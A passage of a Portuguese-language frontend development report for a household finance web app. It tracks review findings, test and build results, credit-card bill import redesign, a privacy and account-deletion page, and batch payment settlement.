| R2-FE-54 | Expiração de chave em UTC | corrigido | Fim do dia escolhido em Brasília; limites pelo dia de Brasília. |
| R2-FE-55 | Planos e investimentos | parcial | Busca com espera. Pendente: validações dos modais e totais do PDF; limpar taxa/vencimento na edição não foi conferido no backend. |
| R2-FE-56 | Chat do agente | pendente | Markdown durante o streaming e restrição de `resolveApiUrl` ficam para rodada própria do chat. |
| R2-FE-57 | Alertas e WhatsApp | corrigido | Campo de dias editável, telefone com teclado numérico, mensagem do servidor no 400. |
| R2-FE-58 | Fotos da compra planejada | pendente | Exclusão de foto depende de confirmar o endpoint no backend. |
| R2-FE-59 | Relatórios | corrigido (etapa 2) | A API passou a devolver `pessoaSecundariaId` nas recorrências; o filtro usa o id e só cai no nome quando o campo não vem. |
| R2-FE-60 | Reset após estorno | pendente | Impacto não reproduzido. |
| R2-FE-61 | Testes | parcial | Specs e2e usam o mês de Brasília; testes unitários novos para R2-FE-40, 41, 42, 45, 47 e 49. Pendente: e2e de formulário, liquidação, reembolso e relatórios. Na etapa 2 entraram os e2e de liquidação em lote e da página de privacidade. |

### 7.5 Sugestões S20 a S30

| Item | Assunto | Status | Observação |
|---|---|---|---|
| S20 | Resumo de validação | implementado | Lista os erros e recebe o foco ao tentar salvar. |
| S21 | Valores travados por pessoa | implementado | Travas implementadas; alternância valor/percentual entregue na etapa 2 (9.9). |
| S22 | Miniaturas e exclusão de fotos | pendente | Ver R2-FE-58. |
| S23 | Datas padrão "hoje" | implementado | Realizar compra e data do saldo inicial. |
| S24 | Saldo acumulado no extrato | pendente | O saldo por linha precisa vir da API para valer com paginação e filtros. |
| S25 | Fechamento | parcial | Justificativa limpa ao cancelar e alvos de 44 px; abrir no mês anterior é decisão de produto. |
| S26 | Abas de relatórios no mobile | pendente | Rodada de UX. |
| S27 | Busca com espera e saldo na retirada | parcial | Espera implementada; aviso de saldo pendente. |
| S28 | Markdown durante o streaming | pendente | Ver R2-FE-56. |
| S29 | Página "Minha conta / Privacidade" | implementado (etapa 2) | Página "Privacidade e dados" com exportação e exclusão. Ver 9.3. |
| S30 | WhatsApp | implementado | `type="tel"`; máscara de exibição e contagem regressiva do reenvio entregues na etapa 2 (9.9). |

### 7.6 Ajustes às mudanças de comportamento da API (rodada 2 do backend)

1. **Liquidar compra no cartão retorna 400.** Na lista, linhas com forma de pagamento de cartão mostram "Compra no cartão: pague pela fatura" (leva a Faturas) no lugar de "Liquidar". O resumo da lista não traz o cartão nem indica a conta consolidada da fatura, então a regra usa a forma de pagamento; uma conta de fatura com forma de cartão também perde o atalho na lista (o pagamento continua disponível na tela da fatura). A tela de detalhe não tem ação de liquidar. **Atualizado na etapa 2:** o resumo passou a trazer `cartaoId` e `ehContaDaFatura`; a regra deixou de usar a forma de pagamento e a conta consolidada da fatura voltou a ter "Liquidar" (9.4).
2. **Token antigo retorna 401 após logout ou troca de espaço.** Respostas de requisições iniciadas antes da troca são descartadas, sem renovação nem logout; as seguintes usam o token novo. Coberto por teste em `api-client.test.ts`.
3. **21º convite pendente retorna 400.** A mensagem do servidor é exibida; coberto por teste em `FamiliaPage.test.tsx`.
4. **`saldoAtual` sem movimentos futuros.** Nenhum rótulo do frontend afirmava o contrário; nada a alterar.
5. **"Gerar ocorrências até" limitado a 24 meses.** Não existe tela que chame essa operação (só o cliente HTTP); quando houver, o seletor deve limitar a data e mostrar a mensagem do servidor.

### 7.7 Defeito encontrado durante a rodada

O aviso de alterações não salvas (R2-FE-10) re-renderizava a página no primeiro evento de digitação e, no navegador, o campo controlado perdia a primeira entrada. O e2e de compra planejada pegou o problema; o estado passou para refs.

## 8. Rodada 2 — Importação de fatura

Redesenho do envio e da revisão de fatura de cartão sobre o contrato novo da API (envio assíncrono com consulta de estado, confirmação e rascunho em lote, sugestão por item, pagador padrão do cartão). O fluxo está descrito em `docs/IMPORTACAO_DE_FATURA.md`. Esta seção registra só o lado do frontend; os itens resolvidos inteiramente na API aparecem como "API".

### 8.1 Resultado das verificações locais

| Verificação | Resultado |
|---|---|
| `npm run lint` | sem erros |
| `npm run contracts:check` | tipos em dia com `contracts/openapi.json` |
| `npm run typecheck` | sem erros |
| `npm run security:audit` | aprovado |
| `npm run coverage` | 236 arquivos, 2.237 testes; 88,8% instruções, 83,9% ramos, 86,0% funções, 90,9% linhas |
| `npm run build`, `pwa:check` | aprovados |
| `npm run bundle:check` | JS inicial 411,4 kB (limite 480) e 133,5 kB gzip (limite 160); a importação continua em rotas carregadas sob demanda |
| `npm run test:e2e` com `E2E_PREVIEW=1` | 18 testes aprovados (desktop, celular e build de produção) |

### 8.2 Achados R2-IMP

| Item | Assunto | Status no frontend | Observação |
|---|---|---|---|
| R2-IMP-01 | Sugestão automática descartada | implementado | `sugestao` é aplicada nos campos vazios ao abrir a revisão, com selo de origem e confiança; IA abaixo de 50% entra desmarcada. |
| R2-IMP-02 | OFX anunciado e recusado | implementado | Mesma lista de extensões e limites do servidor em `validarArquivoFatura`. |
| R2-IMP-03 | Conta gerencial arbitrária | implementado | O fluxo antigo de confirmação direta foi removido; item sem conta gerencial fica em "Faltam dados" e não é enviado. |
| R2-IMP-04 | Dois fluxos divergentes | implementado | Uma entrada só (`ImportarFaturaDropzone`); modal, página e hook antigos removidos. |
| R2-IMP-05 | Cartão e fatura não inferidos | implementado | Nenhum campo antes do envio; a tela trata `aguardandoCartao` com os candidatos devolvidos. |
| R2-IMP-06 | Um pedido por item | implementado | Confirmação por `itens/lote` e rascunho por `rascunhos`, em blocos de 100, com resultado por item. |
| R2-IMP-07 | Memória só por cartão | API | A tela mostra a origem (memória ou histórico) que a API devolve. |
| R2-IMP-08 | Pagador sem padrão | implementado | Pagador padrão do cartão preenche o campo vazio; cadastro de cartão ganhou o campo "Pagador padrão das compras". |
| R2-IMP-09 | Reembolso escondido | implementado | Campos aparecem quando a linha gera reembolso; forma e conta de receita lembradas (da API e da última linha editada). |
| R2-IMP-10 | Sufixo de parcela na descrição | API | A descrição sugerida vem do servidor; a tela não altera o texto. |
| R2-IMP-11 | Lote de um campo, sem filtro | implementado | Lote com vários campos, filtros por situação com contadores, busca, ordenação e agrupamento por estabelecimento. |
| R2-IMP-12 | Teclado e mobile | implementado | J/K, setas, Enter, X e Ctrl+Enter, registrados no diálogo de atalhos; cartões compactos e rodapé fixo no celular; sem controles interativos aninhados. |
| R2-IMP-13 | Trabalho perdido | implementado | Rascunho automático com espera de 1,5 s, cópia local por revisão, recuperação ao reabrir e retomada automática com uma revisão em andamento. |
| R2-IMP-14 | Envio sem arrastar, colar ou progresso | implementado | Arrastar, clicar, colar, vários arquivos em fila e etapas reais do processamento. |
| R2-IMP-15 | Erros genéricos | implementado | Mensagem do servidor em envio, consulta, retomada, rascunho, confirmação e sugestões; nenhum `catch` silencioso em chamadas de API. |
| R2-IMP-16 | Leitura tudo-ou-nada | implementado | Faixa de leitura parcial com a diferença e aceite explícito antes de confirmar. |
| R2-IMP-17 | CSV e PDF genérico fracos | API | — |
| R2-IMP-18 | Duplicata por parcela | implementado | Candidato com parcelamento diferente fica em "Conferir vínculo" e exige aceite (`aceitarParcelaDivergente`). |
| R2-IMP-19 | Qualidade do casamento | parcial | A tela só pré-escolhe correspondência clara e única e mostra motivo e pontos; a regra de pontuação é da API. |
| R2-IMP-20 | "Importar PDF" e página órfã | implementado | Botão, modal e rota `/faturas/importar` removidos. |
| R2-IMP-21 | Sete GETs ao abrir | parcial | Cadastros carregados uma vez e mantidos por 5 minutos; não são refeitos depois do envio. Continuam sendo listas completas. |

Também entregue: `share_target` no manifesto do PWA com tratador no service worker (limitações em `docs/IMPORTACAO_DE_FATURA.md`, seção 3) e atalho "Importar fatura" no app instalado.

### 8.3 Defeitos encontrados durante o trabalho

1. O atalho Ctrl+Enter confirmava mesmo com a leitura parcial sem aceite; passou a respeitar os mesmos bloqueios do botão.
2. A recuperação da cópia local contava como "alteração não salva" uma linha idêntica à do servidor, por diferença na ordem das chaves; a comparação passou a normalizar a linha.
3. A linha de rateio (conta gerencial + valor) estourava a largura no celular; a largura mínima fixa foi removida de `RateiosCell`.
4. Itens ainda não confirmáveis apareciam marcados, em desacordo com o rodapé; a caixa passou a refletir só o que será enviado.
5. A faixa de leitura parcial comparava a diferença com a soma dos itens da tela; passou a usar total impresso e total lido derivados do contrato.
6. O rodapé de confirmação ocupava quase metade da tela no celular; ficou com 62 px.

### 8.4 Pendências

- Lista de itens é progressiva, não virtualizada: com milhares de linhas o DOM cresce conforme a rolagem.
- `share_target` não existe no iOS e depende do service worker ativo.
- Os testes de componente não cobrem todos os campos de "Mais opções" (recorrência, memória) nem os campos de reembolso do preenchimento em lote.

---

## 9. Rodada 2 — Etapa 2

Segunda etapa da rodada 2, feita sobre o contrato novo do backend (horizonte de recorrência, privacidade, liquidação em lote, remoção de dispositivo de push, cancelamento de importação e escopo das chaves de API).

### 9.1 Resultado das verificações locais

| Verificação | Resultado |
|---|---|
| `npm run lint` | 0 erros, 12 avisos (nenhum em arquivo criado nesta etapa) |
| `npm run contracts:check` | ok |
| `npm run typecheck` | ok |
| `npm run security:audit` | ok |
| `npm run coverage` | 246 arquivos, 2.312 testes, todos passam; statements 89,0 %, branches 84,1 %, functions 86,2 %, lines 91,1 % (mínimo 80 %) |
| `npm run build` + `npm run pwa:check` | ok |
| `npm run bundle:check` | JS inicial 411,8 kB (133,6 kB gzip, 5 arquivos); limite 480 kB / 160 kB |
| `E2E_PREVIEW=1 playwright test` | 26 de 26 (desktop, mobile e build de produção) |

### 9.2 Contrato e horizonte da recorrência

- `contracts/openapi.json` e `src/types/generated/api.ts` foram regenerados com `npm run generate:types`. O `DELETE /api/v1/privacidade/dados` saiu do contrato; o frontend não o usava.
- **Horizonte de geração.** O cartão "Quantas contas futuras a recorrência gera" fica na página de espaços (`/familia`) e é alcançado por um atalho na lista de recorrências. Aceita de 1 a 24 meses (padrão 6) ou "Gerar todas", com a explicação do teto de 60 meses. O texto diz que aumentar cria as contas na hora e que diminuir não apaga nada. Só administradores editam; os demais veem o valor atual e o motivo de não poderem mudar.

### 9.3 Privacidade e dados (S29)

- Página `/privacidade`, no menu da conta: "Baixar meus dados (JSON)", "Baixar dados do espaço (ZIP)" (administrador), o quadro "O que acontece em uma exclusão" (apagado, anonimizado, mantido) e a área de exclusão de conta e de espaço.
- **Confirmação em duas etapas.** Primeiro a pessoa digita o e-mail da conta ou o nome exato do espaço. Depois vem a reautenticação pelo Google: o app redireciona com `prompt=select_account`, guarda só a intenção em `sessionStorage` e mantém o `id_token` novo apenas em memória, por até 9 minutos (o servidor aceita 10). Na volta, um segundo diálogo pede a confirmação final. No modo de autenticação de desenvolvimento não há Google e o `idToken` não é enviado.
- **Único administrador (422).** A página avisa antes, quando já dá para saber, e trata a recusa do servidor com a mensagem dele e um link para a página de espaços.
- **Depois da exclusão** o app cancela o push do aparelho, limpa `sessionStorage` e `localStorage` (menos a preferência de tema), descarta a sessão e os caches e vai para o login.
- O fluxo usa redirecionamento em vez de popup porque o cabeçalho `Cross-Origin-Opener-Policy` do app torna popups de login pouco confiáveis.

### 9.4 Liquidação em lote (S3, S4)

- `AppDataTable` ganhou seleção opcional (`selection`): caixa por linha, "selecionar todas" com estado parcial na tabela e nos cards do celular.
- Em contas a pagar e a receber, a barra fixa mostra quantas contas estão marcadas e o saldo em aberto somado. O diálogo lista as contas, o total, a data (hoje), a conta bancária e a forma de pagamento (por padrão, a de cada conta); a última conta e forma usadas ficam lembradas por usuário e espaço.
- O envio usa `liquidar-lote` em pedidos de até 100 contas. O servidor responde por item: as que falharam continuam selecionadas, com o motivo na linha e no diálogo, e o botão vira "Tentar de novo (N)".
- **Quem pode ser liquidado.** A regra passou a usar o contrato: compra no cartão (`cartaoId` sem `ehContaDaFatura`) não tem "Liquidar" nem caixa de seleção e aponta para a fatura; a conta consolidada da fatura (`ehContaDaFatura`) voltou a ter a ação e ganhou o selo "Fatura".
- Correção de layout achada nas capturas de tela: no celular, o valor com "pago · restante" espremia o título do card até sumir; a coluna de valor ficou limitada e o restante vai para a linha de baixo.

### 9.5 Push no logout (R2-FE-43)

O logout chama `POST /alertas/push/subscriptions/remover-dispositivo` com o endpoint do navegador e depois cancela a inscrição local. A chamada usa `fetch` direto, com a identidade capturada antes de a sessão ser limpa, para que um 401 não dispare a renovação de token e recrie a sessão. Falha de rede não impede o logout.

### 9.6 Recorrências por responsável (R2-FE-59)

Corrigido: o relatório filtra por `pessoaSecundariaId`. Coberto por teste com duas pessoas de mesmo nome.

### 9.7 Importação de fatura: cancelar

Cada arquivo em processamento, ou esperando cartão ou senha, tem "Cancelar envio" (`POST /faturas/importacoes/{id}/cancelar`). O servidor devolve `falhou` com `erro.codigo = IMPORTACAO_CANCELADA`; a fila mostra isso como "Envio cancelado", em tom neutro, com "Enviar de novo" e "Remover". Se o processamento terminou antes (422), a tela busca o estado real e segue para a revisão; 404 vira "Este envio não existe mais". Uma resposta de consulta que saiu antes do cancelamento não desfaz o estado cancelado.

### 9.8 Comportamentos novos do servidor

| Comportamento | Situação no frontend |
|---|---|
| 422 ao repetir `Idempotency-Key` com corpo diferente | Não se aplica: o cliente não envia esse cabeçalho em nenhuma chamada. |
| 400 para extrato bancário com mais de 5.000 linhas | O modal "Nova conciliação" mostra a mensagem do servidor (antes exibia o texto do erro de transporte) e avisa o limite antes do envio. |
| 403 para chave de API só de leitura em escrita | A página de chaves de API pede o escopo na criação (Leitura, Escrita ou Worker), mostra o escopo na lista e marca as chaves antigas como "Legado", com a explicação. |

### 9.9 Itens das seções 7 e 8 tratados nesta etapa

| Item | Status | O que foi feito |
|---|---|---|
| R2-FE-49 | corrigido | Seta para baixo leva o foco à grade do calendário; setas, Home/End e PageUp/PageDown percorrem os dias respeitando min/max; Esc devolve o foco ao campo; hoje é marcado com `aria-current`. |
| S21 | implementado | Alternância "Valor (R$)" / "Percentual (%)" no rateio entre pessoas. O percentual é convertido para valor, que continua sendo o que é enviado; as travas valem nos dois modos. |
| S30 | implementado | Máscara de exibição `+55 (31) 99999-8888` (só os dígitos são enviados) e contagem regressiva de 60 s no "Reenviar código". |

### 9.10 Pendências que continuam abertas

| Item | Motivo |
|---|---|
| R2-FE-50 (efeitos sobrescrevem escolhas em prazos) | Exige marcar campos "tocados" em regras encadeadas do formulário de conta; o risco de regressão não cabia nesta etapa. |
| R2-FE-52, resto (cancelar reembolso sem recarregar) | Mexe no fluxo de reembolso do resumo lateral; precisa de teste e2e próprio. |
| S4, "Desfazer" | Liquidar e estornar em seguida geraria duas movimentações; depende de decisão de produto. |
| R2-FE-51, R2-FE-55, R2-FE-56/S28, R2-FE-58/S22, R2-FE-60, S2, S7, S9, S10, S24 a S27 | Sem mudança: os motivos registrados em 7.3 a 7.5 continuam valendo. |
| Pendências de 8.4 | Sem mudança. |
| Reautenticação por popup | Não foi feita (ver 9.3). O custo é a página recarregar na volta do Google; a intenção digitada é preservada. |
| `Gerar ocorrências até` | Continua sem tela; o horizonte por espaço cobre o caso de uso. |


## Dashboard: card "A pagar" e pendências (dez/2026)

- O card "A pagar" mostrava valor com "0 contas pendentes" e o bloco "Pendências" ficava vazio: o backend
  somava as compras no cartão ("Em fatura") que as listas excluíam. A regra agora é do backend (ver
  `docs/DASHBOARD_E_FATURAS.md` do backend): saldo em aberto até o fim do mês, vencidas inclusive, cada fatura
  uma vez. O frontend não soma mais as listas (amostras de 5/10): card, contagem ("N contas em aberto"),
  "Pendências", faixa de vencidas e projetado usam `totalAPagar`, `quantidadeAPagar`, `totalAPagarVencido`,
  `quantidadeAPagarVencidas` e equivalentes do resumo. Item `FaturaCartao` (fatura sem conta) abre `/faturas/:id`.
- Listas de contas: "Visões" saiu da linha própria e foi para a linha dos filtros (`FilterCard.toolbar`).
